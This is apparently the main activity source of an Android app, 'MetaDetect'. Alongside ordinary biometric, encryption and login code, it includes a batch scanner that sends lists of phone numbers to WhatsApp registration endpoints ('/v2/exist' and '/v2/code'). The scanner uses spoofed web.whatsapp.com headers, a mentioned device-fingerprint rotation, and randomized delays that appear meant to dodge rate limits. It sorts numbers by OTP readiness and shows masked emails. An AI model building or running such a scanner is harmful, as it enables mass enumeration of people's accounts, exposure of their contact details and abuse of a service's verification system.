    private fun authenticateBiometric(forEnabling: Boolean) {
        if (biometricPromptShowing) return
        val status = BiometricManager.from(this).canAuthenticate(biometricAuthenticators)
        if (status != BiometricManager.BIOMETRIC_SUCCESS) {
            if (forEnabling) {
                biometricSetupPending = false
                dispatchBiometricSettingResult(false, biometricUnavailableMessage(status))
            } else {
                showBiometricLockOverlay()
                Toast.makeText(this, biometricUnavailableMessage(status), Toast.LENGTH_LONG).show()
            }
            return
        }

        biometricPromptShowing = true
        val prompt = BiometricPrompt(
            this,
            ContextCompat.getMainExecutor(this),
            object : BiometricPrompt.AuthenticationCallback() {
                override fun onAuthenticationSucceeded(result: BiometricPrompt.AuthenticationResult) {
                    biometricPromptShowing = false
                    biometricPrompt = null
                    if (forEnabling) {
                        securityPrefs.edit().putBoolean("biometric_lock_enabled", true).apply()
                        biometricSetupPending = false
                        biometricUnlockRequired = false
                        hideBiometricLockOverlay()
                        dispatchBiometricSettingResult(true, "Kunci biometrik berhasil diaktifkan.")
                        Toast.makeText(this@MainActivity, "Kunci biometrik aktif", Toast.LENGTH_SHORT).show()
                    } else {
                        biometricUnlockRequired = false
                        hideBiometricLockOverlay()
                    }
                }

                override fun onAuthenticationFailed() {
                    Toast.makeText(this@MainActivity, "Biometrik tidak dikenali. Coba lagi.", Toast.LENGTH_SHORT).show()
                }

                override fun onAuthenticationError(errorCode: Int, errString: CharSequence) {
                    biometricPromptShowing = false
                    biometricPrompt = null
                    if (forEnabling) {
                        biometricSetupPending = false
                        dispatchBiometricSettingResult(false, errString.toString())
                    } else {
                        biometricUnlockRequired = true
                        showBiometricLockOverlay()
                        if (errorCode != BiometricPrompt.ERROR_USER_CANCELED &&
                            errorCode != BiometricPrompt.ERROR_NEGATIVE_BUTTON
                        ) {
                            Toast.makeText(this@MainActivity, errString, Toast.LENGTH_LONG).show()
                        }
                    }
                }
            }
        )
        biometricPrompt = prompt
        val promptInfo = BiometricPrompt.PromptInfo.Builder()
            .setTitle(if (forEnabling) "Aktifkan kunci MetaDetect" else "Buka MetaDetect")
            .setSubtitle("Verifikasi dengan biometrik atau kunci layar perangkat")
            .setAllowedAuthenticators(biometricAuthenticators)
            .build()
        prompt.authenticate(promptInfo)
    }

    private fun dispatchLoginAlertSettingResult(enabled: Boolean, message: String) {
        if (!::uiWebView.isInitialized) return
        uiWebView.evaluateJavascript(
            "window.onLoginAlertSettingResult && window.onLoginAlertSettingResult(" +
                enabled + "," + JSONObject.quote(message) + ");",
            null
        )
    }

    private fun setLoginAlertEnabled(enabled: Boolean) {
        if (!enabled) {
            securityPrefs.edit().putBoolean("login_alert_enabled", false).apply()
            dispatchLoginAlertSettingResult(false, "Notifikasi login dimatikan.")
            return
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU &&
            ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS) !=
            PackageManager.PERMISSION_GRANTED
        ) {
            pendingLoginAlertPermission = true
            try {
                notificationPermissionLauncher.launch(Manifest.permission.POST_NOTIFICATIONS)
            } catch (error: Exception) {
                pendingLoginAlertPermission = false
                securityPrefs.edit().putBoolean("login_alert_enabled", false).apply()
                dispatchLoginAlertSettingResult(false, "Izin notifikasi tidak dapat diminta.")
            }
            return
        }
        securityPrefs.edit().putBoolean("login_alert_enabled", true).apply()
        dispatchLoginAlertSettingResult(true, "Notifikasi login di perangkat ini aktif.")
    }

    private fun notifySuccessfulLogin() {
        if (!securityPrefs.getBoolean("login_alert_enabled", false)) return
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU &&
            ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS) !=
            PackageManager.PERMISSION_GRANTED
        ) return

        val manager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                "metadetect_login",
                "Aktivitas Login MetaDetect",
                NotificationManager.IMPORTANCE_DEFAULT
            ).apply {
                description = "Pemberitahuan saat akun MetaDetect berhasil masuk di perangkat ini."
            }
            manager.createNotificationChannel(channel)
        }
        val launchIntent = packageManager.getLaunchIntentForPackage(packageName)
            ?.addFlags(Intent.FLAG_ACTIVITY_CLEAR_TOP or Intent.FLAG_ACTIVITY_SINGLE_TOP)
        val pendingIntent = launchIntent?.let {
            PendingIntent.getActivity(
                this,
                4102,
                it,
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
        }
        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, "metadetect_login")
        } else {
            Notification.Builder(this)
        }
        builder
            .setSmallIcon(android.R.drawable.ic_lock_idle_lock)
            .setContentTitle("Login MetaDetect berhasil")
            .setContentText("Akun Anda baru saja masuk di perangkat ini.")
            .setAutoCancel(true)
            .apply { if (pendingIntent != null) setContentIntent(pendingIntent) }
        manager.notify((System.currentTimeMillis() % Int.MAX_VALUE).toInt(), builder.build())
    }

    private fun historySecretKey(): SecretKey {
        val keyStore = KeyStore.getInstance("AndroidKeyStore").apply { load(null) }
        val alias = "metadetect_history_aes_gcm"
        (keyStore.getKey(alias, null) as? SecretKey)?.let { return it }

        val generator = KeyGenerator.getInstance(KeyProperties.KEY_ALGORITHM_AES, "AndroidKeyStore")
        generator.init(
            KeyGenParameterSpec.Builder(
                alias,
                KeyProperties.PURPOSE_ENCRYPT or KeyProperties.PURPOSE_DECRYPT
            )
                .setBlockModes(KeyProperties.BLOCK_MODE_GCM)
                .setEncryptionPaddings(KeyProperties.ENCRYPTION_PADDING_NONE)
                .setRandomizedEncryptionRequired(true)
                .build()
        )
        return generator.generateKey()
    }

    private fun saveEncryptedHistory(json: String) {
        synchronized(historyCryptoLock) {
            val cipher = Cipher.getInstance("AES/GCM/NoPadding")
            cipher.init(Cipher.ENCRYPT_MODE, historySecretKey())
            val encrypted = cipher.doFinal(json.toByteArray(Charsets.UTF_8))
            val payload = cipher.iv + encrypted
            securityPrefs.edit()
                .putString("encrypted_history", Base64.encodeToString(payload, Base64.NO_WRAP))
                .commit()
        }
    }

    private fun loadEncryptedHistory(): String? {
        synchronized(historyCryptoLock) {
            val encoded = securityPrefs.getString("encrypted_history", null) ?: return null
            val payload = Base64.decode(encoded, Base64.NO_WRAP)
            if (payload.size <= 12) throw IllegalStateException("Data riwayat terenkripsi tidak lengkap.")
            val iv = payload.copyOfRange(0, 12)
            val encrypted = payload.copyOfRange(12, payload.size)
            val cipher = Cipher.getInstance("AES/GCM/NoPadding")
            cipher.init(Cipher.DECRYPT_MODE, historySecretKey(), GCMParameterSpec(128, iv))
            return String(cipher.doFinal(encrypted), Charsets.UTF_8)
        }
    }

    private fun clearEncryptedHistory() {
        securityPrefs.edit().remove("encrypted_history").commit()
    }

    private fun space(w: Int): View =
        View(this).apply {
            layoutParams = LinearLayout.LayoutParams(dp(w), 1)
        }

    private fun chipView(label: String, accent: String): TextView =
        TextView(this).apply {
            text = label
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 11f)
            setTextColor(Color.parseColor(accent))
            background = rounded(
                ColorUtils.blendARGB(Color.parseColor(accent), Color.parseColor(C_BG), 0.88f)
                    .let { String.format("#%06X", 0xFFFFFF and it) },
                ColorUtils.blendARGB(Color.parseColor(accent), Color.parseColor(C_BG), 0.55f)
                    .let { String.format("#%06X", 0xFFFFFF and it) },
                20
            )
            setPadding(dp(12), dp(6), dp(12), dp(6))
        }

    private fun updateStats() {
        statReady.text = "READY $countReady"
        statCooldown.text = "COOL $countCooldown"
        statOther.text = "OTHER $countOther"
        btnCopyReady.text = "✧  READY ($countReady)"
    }

    // ── engine ───────────────────────────────────────────────
    @SuppressLint("SetJavaScriptEnabled")
    private fun setupHiddenEngine() {
        webView = WebView(this).apply {
            visibility = View.GONE
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = false
            settings.allowFileAccess = true
            settings.allowContentAccess = false
            settings.allowFileAccessFromFileURLs = false
            settings.allowUniversalAccessFromFileURLs = false
            settings.mixedContentMode = android.webkit.WebSettings.MIXED_CONTENT_NEVER_ALLOW
            settings.blockNetworkLoads = true
            addJavascriptInterface(JsBridge(), "AndroidBridge")
            webViewClient = object : WebViewClient() {
                override fun onPageFinished(view: WebView?, url: String?) {
                    engineReady = true
                    statusText.text = "◈  ENGINE SIAP • v2.26.42.77"
                    if (::uiWebView.isInitialized) uiWebView.evaluateJavascript("window.onNativeEngineReady && window.onNativeEngineReady();", null)
                }
            }
            loadUrl("file:///android_asset/wa_engine.html")
        }
    }

    private fun showConfigDialog() {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(16), dp(20), dp(8))
        }
        val info = TextView(this).apply {
            text = "Engine memakai versi bisnis tetap:\n2.26.42.77 (SMB iOS)\n\nDevice fingerprint di-rotate otomatis di sisi engine.\nDual-probe: /v2/exist + /v2/code (wa_old)."
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f)
            setTextColor(Color.parseColor(C_MUTED))
            setLineSpacing(dp(4).toFloat(), 1f)
        }
        box.addView(info)
        AlertDialog.Builder(this, android.R.style.Theme_DeviceDefault_Dialog_Alert)
            .setTitle("Konfigurasi Engine")
            .setView(box)
            .setPositiveButton("OK", null)
            .show()
    }

    // ── scan flow ────────────────────────────────────────────
    private fun requireAccountSessionForScan(): Boolean {
        val hasSession = try {
            AccountSessionStore.load(this) != null
        } catch (error: Exception) {
            Log.w("MetaDetectAuth", "Sesi akun lokal tidak dapat dibaca", error)
            false
        }
        if (hasSession) return true

        Toast.makeText(
            this,
            "Masuk atau buat akun MetaDetect terlebih dahulu.",
            Toast.LENGTH_SHORT
        ).show()
        if (::uiWebView.isInitialized) {
            uiWebView.post {
                uiWebView.evaluateJavascript(
                    "window.onRequireAccount && window.onRequireAccount();",
                    null
                )
            }
        }
        return false
    }

    private fun startBatchCheck() {
        if (!requireAccountSessionForScan()) return
        if (!engineReady) {
            Toast.makeText(this, "Engine belum siap", Toast.LENGTH_SHORT).show()
            if (::uiWebView.isInitialized) uiWebView.evaluateJavascript("window.onNativeScanFinished && window.onNativeScanFinished(0, true);", null)
            return
        }
        val numbers = inputPhones.text.toString()
            .lines().map { it.trim() }.filter { it.isNotEmpty() }
        if (numbers.isEmpty()) {
            statusText.text = "⊘  MASUKKAN MINIMAL 1 NOMOR"
            return
        }

        resultContainer.removeAllViews()
        readyNumbers.clear()
        fullLogs.clear()
        countReady = 0
        countCooldown = 0
        countOther = 0
        updateStats()

        uiWebView.evaluateJavascript("window.onNativeScanStarted && window.onNativeScanStarted(${numbers.size});", null)
        btnStart.isEnabled = false
        btnStart.alpha = 0.5f
        btnStop.isEnabled = true
        btnStop.alpha = 1f

        scanJob = scope.launch {
            for (i in numbers.indices) {
                if (!isActive) break
                val raw = numbers[i]
                statusText.text = "◐  MEMERIKSA ${i + 1}/${numbers.size}  •  $raw"
                uiWebView.evaluateJavascript("window.onNativeScanProgress && window.onNativeScanProgress(${i + 1}, ${numbers.size}, ${JSONObject.quote(raw)});", null)
                val result = checkSingleNumber(raw)
                renderResultCard(raw, result, i)
                if (i < numbers.lastIndex && isActive) {
                    delay(Random.nextLong(450, 950))
                }
            }
            statusText.text = "◈  SELESAI  •  ${fullLogs.size}/${numbers.size} DIPROSES"
            uiWebView.evaluateJavascript("window.onNativeScanFinished && window.onNativeScanFinished(${fullLogs.size}, false);", null)
            btnStart.isEnabled = true
            btnStart.alpha = 1f
            btnStop.isEnabled = false
            btnStop.alpha = 0.5f
        }
    }

    private fun stopBatchCheck() {
        scanJob?.cancel()
        statusText.text = "⊘  DIHENTIKAN PENGGUNA"
        uiWebView.evaluateJavascript("window.onNativeScanFinished && window.onNativeScanFinished(${fullLogs.size}, true);", null)
        btnStart.alpha = 1f
        btnStop.isEnabled = false
        btnStop.alpha = 0.5f
    }

    private suspend fun checkSingleNumber(rawPhone: String): JSONObject {
        return try {
            val payloadStr = buildPayloadViaBridge(rawPhone)
            val payload = JSONObject(payloadStr)
            if (!payload.optBoolean("success", false)) {
                return JSONObject().apply {
                    put("success", false)
                    put("phone", rawPhone)
                    put("state", "INVALID_INPUT")
                    put("description", payload.optString("error", "Format nomor tidak valid"))
                    put("isReady", false)
                    put("isCooldown", false)
                }
            }

            val userAgent = payload.getString("userAgent")
            val phoneInfo = payload.getJSONObject("phoneInfo")
            val lg = phoneInfo.optString("lg", "id")
            val iso = phoneInfo.optString("iso", "ID")
            val acceptLang = "$lg-$iso,$lg;q=0.9,en;q=0.8"

            val existObj = payload.getJSONObject("exist")
            val existRaw = withContext(Dispatchers.IO) {
                postWA(existObj.getString("url"), existObj.getString("body"), userAgent, acceptLang)
            }

            val codeRaw = if (shouldProbeCodeEndpoint(existRaw)) {
                delay(Random.nextLong(180, 380))
                val codeObj = payload.getJSONObject("code")
                withContext(Dispatchers.IO) {
                    postWA(codeObj.getString("url"), codeObj.getString("body"), userAgent, acceptLang)
                }
            } else {
                existRaw
            }

            val parsedStr = parseResponseViaBridge(phoneInfo.toString(), existRaw, codeRaw)
            JSONObject(parsedStr)
        } catch (e: CancellationException) {
            throw e
        } catch (e: Exception) {
            JSONObject().apply {
                put("success", false)
                put("phone", rawPhone)
                put("state", "ERROR")
                put("description", e.message ?: "Gagal memproses")
                put("isReady", false)
                put("isCooldown", false)
            }
        }
    }

    private fun shouldProbeCodeEndpoint(existRaw: String): Boolean {
        return try {
            val obj = JSONObject(existRaw)
            val status = obj.optString("status", "")
            val reason = obj.optString("reason", "")
            val smsWait = obj.optInt("sms_wait", 0)
            val sendSmsWait = obj.optInt("send_sms_wait", 0)
            val hasCustomBlock = obj.has("custom_block_screen") && !obj.isNull("custom_block_screen")
            val skipReasons = setOf(
                "blocked", "banned", "invalid", "error", "rate_limit", "temporarily_unavailable"
            )
            if (status.equals("fail", true) || skipReasons.any { reason.contains(it, true) }) return false
            if (hasCustomBlock) return true
            smsWait > 0 || sendSmsWait > 0 || status.equals("ok", true)
        } catch (_: Exception) {
            true
        }
    }

    private suspend fun buildPayloadViaBridge(phone: String): String {
        val id = UUID.randomUUID().toString()
        val deferred = CompletableDeferred<String>()
        pendingBuilds[id] = deferred
        withContext(Dispatchers.Main) {
            val js = """
                (function() {
                    try {
                        if (typeof window.runDualBuild !== 'function') {
                            AndroidBridge.onError(${JSONObject.quote(id)}, 'Wrapper runDualBuild tidak ditemukan di wa_engine.html');
                            return;
                        }
                        window.runDualBuild(${JSONObject.quote(id)}, ${JSONObject.quote(phone)}, '{}');
                    } catch (error) {
                        AndroidBridge.onError(${JSONObject.quote(id)}, String(error && error.message ? error.message : error));
                    }
                })();
            """.trimIndent()
            webView.evaluateJavascript(js, null)
        }
        return try {
            withTimeout(8000) { deferred.await() }
        } finally {
            pendingBuilds.remove(id)
        }
    }

    private suspend fun parseResponseViaBridge(phoneInfoJson: String, existRaw: String, codeRaw: String): String {
        val id = UUID.randomUUID().toString()
        val deferred = CompletableDeferred<String>()
        pendingParses[id] = deferred
        withContext(Dispatchers.Main) {
            val js = """
                (function() {
                    try {
                        if (typeof window.runDualParse !== 'function') {
                            AndroidBridge.onError(${JSONObject.quote(id)}, 'Wrapper runDualParse tidak ditemukan di wa_engine.html');
                            return;
                        }
                        window.runDualParse(
                            ${JSONObject.quote(id)},
                            $phoneInfoJson,
                            ${JSONObject.quote(existRaw)},
                            ${JSONObject.quote(codeRaw)}
                        );
                    } catch (error) {
                        AndroidBridge.onError(${JSONObject.quote(id)}, String(error && error.message ? error.message : error));
                    }
                })();
            """.trimIndent()
            webView.evaluateJavascript(js, null)
        }
        return try {
            withTimeout(8000) { deferred.await() }
        } finally {
            pendingParses.remove(id)
        }
    }

    private fun postWA(url: String, body: String, userAgent: String, acceptLang: String): String {
        val mediaType = "application/x-www-form-urlencoded".toMediaType()
        val requestBody = body.toRequestBody(mediaType)
        val request = Request.Builder()
            .url(url)
            .post(requestBody)
            .header("User-Agent", userAgent)
            .header("Accept", "*/*")
            .header("Accept-Language", acceptLang)
            .header("Content-Type", "application/x-www-form-urlencoded")
            .header("Origin", "https://web.whatsapp.com")
            .header("Referer", "https://web.whatsapp.com/")
            .build()
        waHttpClient.newCall(request).execute().use { response ->
            val body = response.body?.string().orEmpty()
            if (!response.isSuccessful) {
                Log.w("MetaDetectOTP", "postWA HTTP ${response.code}: ${body.take(240)}")
            }
            return body.ifBlank { "{}" }
        }
    }

    private fun renderResultCard(raw: String, result: JSONObject, index: Int) {
        val isReady = result.optBoolean("isReady", false)
        val isCooldown = result.optBoolean("isCooldown", false)
        val state = result.optString("state", "UNKNOWN")
        val description = result.optString("description", "")
        val country = result.optString("country", "")
        val cooldown = result.optString("cooldown", "")
        val email = result.optString("maskedEmail", "")

        when {
            isReady -> {
                countReady++
                readyNumbers.add(raw)
            }
            isCooldown -> countCooldown++
            else -> countOther++
        }
        updateStats()

        val accent = when {
            isReady -> C_READY
            isCooldown -> C_COOL
            else -> C_BAD
        }
        val label = when {
            isReady -> "◈ READY"
            isCooldown -> "◐ COOLDOWN"
            else -> "⊘ $state"
        }

        val card = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            background = rounded(C_SURFACE, C_BORDER, 12)
            setPadding(dp(12), dp(12), dp(12), dp(12))
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            ).apply {
                bottomMargin = dp(8)
            }
            elevation = dp(2).toFloat()
        }

        card.addView(accentBar(accent))

        val content = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f)
        }

        val phoneTv = TextView(this).apply {
            text = raw
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 13f)
            setTextColor(Color.parseColor(C_TEXT))
        }
        content.addView(phoneTv)

        val statusTv = TextView(this).apply {
            text = label
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 11f)
            setTextColor(Color.parseColor(accent))
            setPadding(0, dp(2), 0, 0)
        }
        content.addView(statusTv)

        val extra = buildString {
            if (country.isNotBlank()) append(country)
            if (cooldown.isNotBlank()) {
                if (isNotEmpty()) append(" • ")
                append(cooldown)
            }
            if (email.isNotBlank()) {
                if (isNotEmpty()) append(" • ")
                append(email)
            }
            if (description.isNotBlank() && !isReady) {
                if (isNotEmpty()) append(" • ")
                append(description)
            }
        }
        if (extra.isNotBlank()) {
            val extraTv = TextView(this).apply {
                text = extra
                typeface = Typeface.MONOSPACE
                setTextSize(TypedValue.COMPLEX_UNIT_SP, 10f)
                setTextColor(Color.parseColor(C_DIM))
                setPadding(0, dp(2), 0, 0)
            }
            content.addView(extraTv)
        }

        card.addView(content)
        resultContainer.addView(card)
        fadeInReveal(card, (index % 5) * 30L)

        val logLine = "$raw | $label | $extra".trim()
        fullLogs.add(logLine)

        // Forward the full engine response to the UI callback defined in index.html.
        // The former onNativeResult callback did not exist in the WebView UI,
        // so scan cards were only added to the hidden native compatibility view.
        uiWebView.evaluateJavascript(
            "window.onNativeScanResult && window.onNativeScanResult(${JSONObject.quote(result.toString())});",
            null
        )
    }

    private fun saveTextFileToDownloads(requestedName: String, text: String) {
        val safeName = requestedName
            .replace(Regex("[^A-Za-z0-9._-]"), "_")
            .take(100)
            .ifBlank { "metadetect-report.txt" }
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                val values = ContentValues().apply {
                    put(MediaStore.Downloads.DISPLAY_NAME, safeName)
                    put(MediaStore.Downloads.MIME_TYPE, "text/plain")
                    put(MediaStore.Downloads.RELATIVE_PATH, Environment.DIRECTORY_DOWNLOADS)
                    put(MediaStore.Downloads.IS_PENDING, 1)
                }
                val uri = contentResolver.insert(MediaStore.Downloads.EXTERNAL_CONTENT_URI, values)
                    ?: throw IllegalStateException("Tidak dapat membuat file di Download")
                try {
                    contentResolver.openOutputStream(uri)?.use { output ->
                        output.write(text.toByteArray(Charsets.UTF_8))
                    } ?: throw IllegalStateException("Tidak dapat menulis file laporan")
                    val complete = ContentValues().apply {
                        put(MediaStore.Downloads.IS_PENDING, 0)
                    }
                    contentResolver.update(uri, complete, null, null)
                } catch (e: Exception) {
                    contentResolver.delete(uri, null, null)
                    throw e
                }
                copyTextToClipboard("MetaDetect Report", text)
                Toast.makeText(this, "Laporan tersimpan di Download/$safeName", Toast.LENGTH_LONG).show()
            } else {
                val directory = getExternalFilesDir(Environment.DIRECTORY_DOWNLOADS) ?: filesDir
                if (!directory.exists() && !directory.mkdirs()) {
                    throw IllegalStateException("Folder laporan tidak dapat dibuat")
                }
                File(directory, safeName).writeText(text, Charsets.UTF_8)
                copyTextToClipboard("MetaDetect Report", text)
                Toast.makeText(this, "Laporan tersimpan di folder Download MetaDetect/$safeName", Toast.LENGTH_LONG).show()
            }
        } catch (e: Exception) {
            copyTextToClipboard("MetaDetect Report", text)
            Toast.makeText(this, "Gagal menyimpan TXT. Laporan sudah disalin ke clipboard.", Toast.LENGTH_LONG).show()
        }
    }

    private suspend fun authApiRequest(
        path: String,
        method: String = "POST",
        payload: JSONObject? = null,
        bearer: String? = null
    ): JSONObject = withContext(Dispatchers.IO) {
        val baseUrl = BuildConfig.AUTH_API_BASE_URL.trim().trimEnd('/')
        if (baseUrl.isBlank() || baseUrl.contains("YOUR-VERCEL", ignoreCase = true)) {
            throw IllegalStateException("Alamat backend belum dikonfigurasi. Isi METADETECT_AUTH_API_BASE_URL saat build APK.")
        }

        val builder = Request.Builder()
            .url(baseUrl + path)
            .header("Accept", "application/json")
        if (!bearer.isNullOrBlank()) {
            builder.header("Authorization", "Bearer " + bearer)
        }

        val jsonBody = (payload ?: JSONObject())
            .toString()
            .toRequestBody("application/json; charset=utf-8".toMediaType())
        val request = when (method.uppercase()) {
            "GET" -> builder.get().build()
            "POST" -> builder.post(jsonBody).build()
            else -> throw IllegalArgumentException("Unsupported auth request method")
        }

        authHttpClient.newCall(request).execute().use { response ->
            val raw = response.body?.string().orEmpty()
            val data = try {
                JSONObject(raw)
            } catch (_: Exception) {
                JSONObject()
            }
            if (!response.isSuccessful) {
                throw AuthApiException(
                    response.code,
                    data.optString("error", "Permintaan akun gagal (" + response.code + ").")
                )
            }
            data
        }
    }

    private fun dispatchAuthSuccess(account: JSONObject, offline: Boolean = false) {
        if (!::uiWebView.isInitialized) return
        uiWebView.evaluateJavascript(
            "window.onAuthSuccess && window.onAuthSuccess(" +
                JSONObject.quote(account.toString()) + "," + offline + ");",
            null
        )
    }

    private fun dispatchAuthCleared() {
        if (!::uiWebView.isInitialized) return
        uiWebView.evaluateJavascript("window.onAuthCleared && window.onAuthCleared();", null)
    }

    private fun dispatchAuthError(message: String) {
        if (!::uiWebView.isInitialized) return
        uiWebView.evaluateJavascript(
            "window.onGoogleSignInError && window.onGoogleSignInError(" +
                JSONObject.quote(message) + ");",
            null
        )
    }

    private fun dispatchOwnerLookup(result: JSONObject) {
        if (!::uiWebView.isInitialized) return
        uiWebView.evaluateJavascript(
            "window.onOwnerLookupResult && window.onOwnerLookupResult(" +
                JSONObject.quote(result.toString()) + ");",
            null
        )
    }

    private suspend fun persistAuthResponse(response: JSONObject) {
        val token = response.optString("session")
        val account = response.optJSONObject("account")
            ?: throw IllegalStateException("Server tidak mengirim data akun.")
        if (token.length !in 40..100) {
            throw IllegalStateException("Server mengirim sesi yang tidak valid.")
        }
        withContext(Dispatchers.IO) {
            AccountSessionStore.save(this@MainActivity, token, account)
        }
        pendingSetupToken = null
        dispatchAuthSuccess(account, false)
        runCatching { notifySuccessfulLogin() }
            .onFailure { Log.w("MetaDetectAuth", "Notifikasi login gagal ditampilkan", it) }
    }

    private fun restoreStoredAuthSession() {
        val cached = AccountSessionStore.load(this) ?: return
        scope.launch {
            try {
                val response = authApiRequest(
                    path = "/api/auth/me",
                    method = "GET",
                    bearer = cached.token
                )
                val account = response.optJSONObject("account")
                    ?: throw IllegalStateException("Data akun dari server tidak lengkap.")
                withContext(Dispatchers.IO) {
                    AccountSessionStore.save(this@MainActivity, cached.token, account)
                }
                dispatchAuthSuccess(account, false)
            } catch (error: AuthApiException) {
                if (error.statusCode == 401) {
                    AccountSessionStore.clear(this@MainActivity)
                    dispatchAuthCleared()
                } else {
                    dispatchAuthSuccess(cached.account, true)
                }
            } catch (error: Exception) {
                Log.w("MetaDetectAuth", "Sesi akun belum dapat diverifikasi", error)
                dispatchAuthSuccess(cached.account, true)
            }
        }
    }

    private fun submitAccountSetup(username: String, password: String, displayName: String) {
        val setupToken = pendingSetupToken
        if (setupToken.isNullOrBlank()) {
            dispatchAuthError("Sesi pendaftaran sudah berakhir. Masuk dengan Google kembali.")
            return
        }
        val cleanUsername = username.trim().lowercase()
        val cleanName = displayName.trim()
        if (!Regex("^[a-z0-9_]{3,20}$").matches(cleanUsername)) {
            dispatchAuthError("Username harus 3–20 karakter: huruf kecil, angka, atau underscore.")
            return
        }
        if (password.length < 10 || password.length > 128) {
            dispatchAuthError("Password harus 10–128 karakter.")
            return
        }
        if (cleanName.isEmpty() || cleanName.length > 40) {
            dispatchAuthError("Nama tampilan harus 1–40 karakter.")
            return
        }
        scope.launch {
            try {
                setGoogleSignInLoading(true)
                val response = authApiRequest(
                    path = "/api/auth/setup",
                    payload = JSONObject()
                        .put("setupToken", setupToken)
                        .put("username", cleanUsername)
                        .put("password", password)
                        .put("displayName", cleanName)
                )
                persistAuthResponse(response)
                Toast.makeText(this@MainActivity, "Akun MetaDetect berhasil dibuat", Toast.LENGTH_SHORT).show()
            } catch (error: Exception) {
                dispatchAuthError(error.message ?: "Pendaftaran akun gagal.")
            } finally {
                setGoogleSignInLoading(false)
            }
        }
    }

    private fun loginWithPassword(login: String, password: String) {
        val cleanLogin = login.trim().lowercase()
        if (cleanLogin.isEmpty()) {
            dispatchAuthError("Username atau email wajib diisi.")
            return
        }
        if (password.isEmpty() || password.length > 128) {
            dispatchAuthError("Password wajib diisi.")
            return
        }
        scope.launch {
            try {
                setGoogleSignInLoading(true)
                val response = authApiRequest(
                    path = "/api/auth/login",
                    payload = JSONObject()
                        .put("login", cleanLogin)
                        .put("password", password)
                )
                persistAuthResponse(response)
                Toast.makeText(this@MainActivity, "Berhasil masuk ke MetaDetect", Toast.LENGTH_SHORT).show()
            } catch (error: Exception) {
                val message = when {
                    error is AuthApiException && error.statusCode == 401 ->
                        "Username/email atau password salah."
                    error is AuthApiException && error.statusCode == 429 ->
                        error.message ?: "Terlalu banyak percobaan login. Coba lagi nanti."
                    else -> error.message ?: "Login gagal."
                }
                dispatchAuthError(message)
            } finally {
                setGoogleSignInLoading(false)
            }
        }
    }

    private fun searchOwnerAccounts(query: String) {
        val cached = AccountSessionStore.load(this)
        if (cached == null) {
            dispatchOwnerLookup(JSONObject().put("error", "Silakan login kembali."))
            return
        }
        val cleanQuery = query.trim()
        if (cleanQuery.length < 3 || cleanQuery.length > 120) {
            dispatchOwnerLookup(JSONObject().put("error", "Masukkan minimal 3 karakter."))
            return
        }
        scope.launch {
            try {
                val encoded = java.net.URLEncoder.encode(cleanQuery, "UTF-8")
                val response = authApiRequest(
                    path = "/api/owner/accounts?q=" + encoded,
                    method = "GET",
                    bearer = cached.token
                )
                dispatchOwnerLookup(response)
            } catch (error: Exception) {
                dispatchOwnerLookup(
                    JSONObject().put("error", error.message ?: "Pencarian akun gagal.")
                )
            }
        }
    }

    private fun logoutAccount() {
        scope.launch {
            val cached = AccountSessionStore.load(this@MainActivity)
            try {
                if (cached != null) {
                    authApiRequest(
                        path = "/api/auth/logout",
                        method = "POST",
                        payload = JSONObject(),
                        bearer = cached.token
                    )
                }
            } catch (error: Exception) {
                Log.w("MetaDetectAuth", "Sesi lokal dihapus; pencabutan server belum terkonfirmasi", error)
            } finally {
                AccountSessionStore.clear(this@MainActivity)
                pendingSetupToken = null
                clearGoogleCredentialState()
                dispatchAuthCleared()
            }
        }
    }

    private fun setGoogleSignInLoading(loading: Boolean) {
        if (!::uiWebView.isInitialized || uiWebView.visibility != View.VISIBLE) return
        uiWebView.evaluateJavascript(
            "window.onGoogleSignInLoading && window.onGoogleSignInLoading($loading);",
            null
        )
    }

    private fun dispatchGoogleSignInError(message: String) {
        if (!::uiWebView.isInitialized) return
        uiWebView.evaluateJavascript(
            "window.onGoogleSignInError && window.onGoogleSignInError(${JSONObject.quote(message)});",
            null
        )
    }

    /**
     * Native Google authentication through Android Credential Manager.
     * The ID token is deliberately kept out of WebView/localStorage.
     * No backend session is created until a server endpoint verifies the token.
     */
    private fun startGoogleSignIn() {
        if (WEB_CLIENT_ID.isBlank() || WEB_CLIENT_ID.contains("YOUR_CLIENT_ID")) {
            dispatchAuthError("Konfigurasi Google Client ID belum tersedia.")
            return
        }

        scope.launch {
            setGoogleSignInLoading(true)
            try {
                val nonceResponse = authApiRequest("/api/auth/nonce")
                val nonce = nonceResponse.optString("nonce")
                if (nonce.length < 32) {
                    throw IllegalStateException("Server tidak memberikan tantangan login yang valid.")
                }

                val googleOption = GetSignInWithGoogleOption.Builder(
                    serverClientId = WEB_CLIENT_ID
                )
                    .setNonce(nonce)
                    .build()

                val request = GetCredentialRequest.Builder()
                    .addCredentialOption(googleOption)
                    .build()

                val result = CredentialManager.create(this@MainActivity).getCredential(
                    request = request,
                    context = this@MainActivity
                )

                val credential = result.credential
                if (credential !is CustomCredential ||
                    credential.type != GoogleIdTokenCredential.TYPE_GOOGLE_ID_TOKEN_CREDENTIAL
                ) {
